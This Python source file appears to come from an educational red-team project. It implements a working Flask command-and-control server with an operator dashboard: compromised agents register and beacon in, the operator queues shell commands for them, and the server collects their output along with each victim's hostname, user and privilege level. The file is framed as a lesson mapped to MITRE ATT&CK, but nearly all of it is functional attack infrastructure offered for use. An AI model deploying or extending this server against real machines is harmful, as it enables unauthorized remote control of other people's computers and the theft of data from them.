"""
modules/server.py - C2 Command and Control server with dashboard

LESSON: The C2 server is the attacker's control panel.
It receives beacons from compromised machines, lets the
operator issue commands, and tracks everything.

Real C2 frameworks like Cobalt Strike have:
  - A "team server" (this file)
  - A GUI client operators connect to
  - Listener profiles to blend traffic with normal HTTP/S
  - Malleable C2 profiles to mimic legitimate software

We build a web-based dashboard using Flask so you can
see everything in your browser — just like real operators do.

MITRE ATT&CK: T1071 - Application Layer Protocol
Using HTTP for C2 to blend with normal web traffic.
"""

from flask import Flask, request, jsonify, render_template_string
from datetime import datetime
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.mitre import TECHNIQUES, KILL_CHAIN

app = Flask(__name__)

# In-memory storage — in real C2 this would be a database
AGENTS   = {}   # registered agents
COMMANDS = {}   # pending commands per agent
RESULTS  = []   # command results
EVENTS   = []   # all events log


def log_event(event_type, data):
    """Log an event with MITRE ATT&CK mapping."""
    EVENTS.append({
        "type":      event_type,
        "data":      data,
        "timestamp": datetime.now().strftime("%H:%M:%S"),
    })


# ── Dashboard HTML ──────────────────────────────────────────────────────────────

DASHBOARD = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta http-equiv="refresh" content="5">
<title>RedTeam C2 — Operator Dashboard</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:'Segoe UI',monospace;background:#0d1117;
       color:#c9d1d9;line-height:1.5}
  header{background:#161b22;border-bottom:2px solid #e74c3c;
         padding:16px 24px;display:flex;
         justify-content:space-between;align-items:center}
  header h1{color:#e74c3c;font-size:1.3em}
  header .status{color:#2ecc71;font-size:13px}
  .grid{display:grid;grid-template-columns:1fr 1fr;
        gap:16px;padding:16px;max-width:1400px;margin:0 auto}
  .full{grid-column:1/-1}
  .card{background:#161b22;border:1px solid #30363d;
        border-radius:8px;padding:16px}
  .card h2{color:#58a6ff;font-size:14px;margin-bottom:12px;
           text-transform:uppercase;letter-spacing:1px}
  .stats{display:flex;gap:12px;margin-bottom:16px}
  .stat{flex:1;background:#21262d;border-radius:6px;
        padding:12px;text-align:center}
  .stat-num{font-size:2em;font-weight:bold;display:block}
  table{width:100%;border-collapse:collapse;font-size:13px}
  th{background:#21262d;color:#8b949e;padding:8px;
     text-align:left;font-size:12px}
  td{padding:8px;border-bottom:1px solid #21262d;
     vertical-align:top}
  tr:hover{background:#1c2128}
  .badge{display:inline-block;padding:2px 8px;border-radius:4px;
         font-size:11px;font-weight:bold}
  .active{background:#1a3a1a;color:#2ecc71;border:1px solid #2ecc71}
  .dead{background:#3a1a1a;color:#e74c3c;border:1px solid #e74c3c}
  code{background:#21262d;padding:2px 6px;border-radius:3px;
       color:#79c0ff;font-size:12px}
  .cmd-form{display:flex;gap:8px;margin-top:12px}
  .cmd-form input{flex:1;background:#21262d;border:1px solid #30363d;
                  color:#c9d1d9;padding:8px;border-radius:4px;
                  font-family:monospace}
  .cmd-form select{background:#21262d;border:1px solid #30363d;
                   color:#c9d1d9;padding:8px;border-radius:4px}
  .cmd-form button{background:#e74c3c;color:white;border:none;
                   padding:8px 16px;border-radius:4px;cursor:pointer}
  .cmd-form button:hover{background:#c0392b}
  .kill-chain{display:flex;gap:4px;flex-wrap:wrap;margin-top:8px}
  .kc-step{padding:4px 10px;border-radius:4px;font-size:11px;
           background:#21262d;color:#8b949e;border:1px solid #30363d}
  .kc-active{background:#1a2a3a;color:#58a6ff;border-color:#58a6ff}
  .event{padding:6px 8px;border-left:3px solid #e74c3c;
         margin-bottom:6px;background:#1a1a2e;border-radius:0 4px 4px 0;
         font-size:12px}
  .event-time{color:#8b949e;font-size:11px}
  .mitre-badge{background:#2a1a3a;color:#9b59b6;border:1px solid #9b59b6;
               padding:2px 8px;border-radius:4px;font-size:11px;
               margin:2px;display:inline-block}
</style>
</head>
<body>
<header>
  <h1>🔴 RedTeam C2 — Operator Dashboard</h1>
  <div class="status">
    ● LIVE | Agents: {{ agents|length }} |
    Commands: {{ total_commands }} |
    Auto-refresh: 5s
  </div>
</header>

<div class="grid">

  <!-- Stats -->
  <div class="card full">
    <div class="stats">
      <div class="stat">
        <span class="stat-num" style="color:#e74c3c">
          {{ agents|length }}</span>
        <div style="color:#8b949e;font-size:12px">Active Agents</div>
      </div>
      <div class="stat">
        <span class="stat-num" style="color:#f39c12">
          {{ total_commands }}</span>
        <div style="color:#8b949e;font-size:12px">Commands Issued</div>
      </div>
      <div class="stat">
        <span class="stat-num" style="color:#2ecc71">
          {{ results|length }}</span>
        <div style="color:#8b949e;font-size:12px">Results Received</div>
      </div>
      <div class="stat">
        <span class="stat-num" style="color:#9b59b6">
          {{ events|length }}</span>
        <div style="color:#8b949e;font-size:12px">Events Logged</div>
      </div>
    </div>

    <!-- Kill Chain -->
    <div style="font-size:12px;color:#8b949e;margin-bottom:6px">
      KILL CHAIN COVERAGE</div>
    <div class="kill-chain">
      {% for step in kill_chain %}
      <div class="kc-step {% if step in active_tactics %}kc-active{% endif %}">
        {{ step }}
      </div>
      {% endfor %}
    </div>
  </div>

  <!-- Agents -->
  <div class="card">
    <h2>💻 Compromised Hosts</h2>
    {% if agents %}
    <table>
      <thead>
        <tr><th>Agent ID</th><th>Hostname</th><th>OS</th>
            <th>User</th><th>IP</th><th>Privilege</th><th>Status</th></tr>
      </thead>
      <tbody>
        {% for aid, agent in agents.items() %}
        <tr>
          <td><code>{{ aid }}</code></td>
          <td>{{ agent.hostname }}</td>
          <td>{{ agent.os }}</td>
          <td>{{ agent.username }}</td>
          <td>{{ agent.ip }}</td>
          <td>
            <span class="badge"
              style="background:{% if agent.privilege=='admin' %}
                #3a1a1a{% else %}#1a2a1a{% endif %};
              color:{% if agent.privilege=='admin' %}
                #e74c3c{% else %}#2ecc71{% endif %}">
              {{ agent.privilege|upper }}
            </span>
          </td>
          <td><span class="badge active">ACTIVE</span></td>
        </tr>
        {% endfor %}
      </tbody>
    </table>

    <!-- Command form -->
    <form method="POST" action="/operator/command">
      <div class="cmd-form" style="margin-top:16px">
        <select name="agent_id">
          {% for aid in agents %}
          <option value="{{ aid }}">{{ aid }}</option>
          {% endfor %}
        </select>
        <input type="text" name="command"
               placeholder="whoami | hostname | ifconfig | ps aux">
        <button type="submit">▶ Execute</button>
      </div>
    </form>
    {% else %}
    <p style="color:#484f58;font-style:italic">
      No agents connected. Start an agent to begin.</p>
    {% endif %}
  </div>

  <!-- Events -->
  <div class="card">
    <h2>📡 Live Events</h2>
    {% for event in events[-15:]|reverse %}
    <div class="event">
      <span class="event-time">{{ event.timestamp }}</span>
      <strong style="color:#58a6ff"> [{{ event.type }}]</strong>
      {{ event.data }}
    </div>
    {% endfor %}
  </div>

  <!-- Results -->
  <div class="card full">
    <h2>📋 Command Results</h2>
    {% if results %}
    <table>
      <thead>
        <tr><th>Time</th><th>Agent</th><th>Command</th><th>Output</th></tr>
      </thead>
      <tbody>
        {% for r in results[-20:]|reverse %}
        <tr>
          <td style="color:#8b949e;white-space:nowrap">
            {{ r.timestamp[:19] }}</td>
          <td><code>{{ r.agent_id }}</code></td>
          <td><code style="color:#f39c12">{{ r.command }}</code></td>
          <td style="color:#2ecc71">{{ r.output }}</td>
        </tr>
        {% endfor %}
      </tbody>
    </table>
    {% else %}
    <p style="color:#484f58;font-style:italic">
      No results yet. Issue a command to an agent.</p>
    {% endif %}
  </div>

  <!-- MITRE ATT&CK -->
  <div class="card full">
    <h2>🛡️ MITRE ATT&CK Coverage</h2>
    <table>
      <thead>
        <tr><th>ID</th><th>Technique</th><th>Tactic</th>
            <th>Description</th><th>Detection</th></tr>
      </thead>
      <tbody>
        {% for tid, tech in techniques.items() %}
        <tr>
          <td><span class="mitre-badge">{{ tech.id }}</span></td>
          <td style="color:#c9d1d9">{{ tech.name }}</td>
          <td style="color:#8b949e;font-size:12px">{{ tech.tactic }}</td>
          <td style="font-size:12px">{{ tech.description }}</td>
          <td style="font-size:12px;color:#2ecc71">{{ tech.detection }}</td>
        </tr>
        {% endfor %}
      </tbody>
    </table>
  </div>

</div>
</body>
</html>
"""


# ── API Routes ──────────────────────────────────────────────────────────────────

@app.route("/")
def dashboard():
    """Main operator dashboard."""
    active_tactics = set(
        TECHNIQUES[t]["tactic"]
        for t in TECHNIQUES
    )
    total_commands = sum(len(v) for v in COMMANDS.values())

    return render_template_string(
        DASHBOARD,
        agents=AGENTS,
        results=RESULTS,
        events=EVENTS,
        techniques=TECHNIQUES,
        kill_chain=KILL_CHAIN,
        active_tactics=active_tactics,
        total_commands=total_commands,
    )


@app.route("/agent/register", methods=["POST"])
def agent_register():
    """Agent calls this to register with C2."""
    data     = request.json
    agent_id = data.get("agent_id")

    AGENTS[agent_id] = data
    COMMANDS[agent_id] = []

    log_event("AGENT_REGISTERED",
              f"{agent_id} @ {data.get('hostname')} "
              f"({data.get('os')}) — {data.get('privilege')} privileges")

    print(f"  [+] New agent: {agent_id} from {data.get('hostname')}")
    return jsonify({"status": "registered", "agent_id": agent_id})


@app.route("/agent/beacon/<agent_id>")
def agent_beacon(agent_id):
    """Agent beacons here to get pending commands."""
    if agent_id in AGENTS:
        AGENTS[agent_id]["last_seen"] = datetime.now().isoformat()

    commands = COMMANDS.get(agent_id, [])
    COMMANDS[agent_id] = []  # Clear after sending

    if commands:
        log_event("COMMANDS_SENT",
                  f"{len(commands)} command(s) sent to {agent_id}")

    return jsonify({"agent_id": agent_id, "commands": commands})


@app.route("/agent/result", methods=["POST"])
def agent_result():
    """Agent sends command results here."""
    data = request.json
    RESULTS.append(data)

    log_event("RESULT_RECEIVED",
              f"{data.get('agent_id')} — {data.get('command')}: "
              f"{data.get('output','')[:50]}")

    return jsonify({"status": "received"})


@app.route("/operator/command", methods=["POST"])
def operator_command():
    """Operator issues a command to an agent via dashboard."""
    agent_id = request.form.get("agent_id")
    command  = request.form.get("command", "").strip()

    if not command or agent_id not in AGENTS:
        return "Invalid", 400

    cmd = {
        "id":        f"cmd-{len(RESULTS)+1}",
        "type":      "shell",
        "command":   command,
        "issued_at": datetime.now().isoformat()
    }

    if agent_id not in COMMANDS:
        COMMANDS[agent_id] = []
    COMMANDS[agent_id].append(cmd)

    log_event("COMMAND_QUEUED",
              f"Operator → {agent_id}: {command}")

    print(f"  [C2] Command queued for {agent_id}: {command}")

    from flask import redirect
    return redirect("/")


@app.route("/api/agents")
def api_agents():
    return jsonify(AGENTS)


@app.route("/api/results")
def api_results():
    return jsonify(RESULTS)
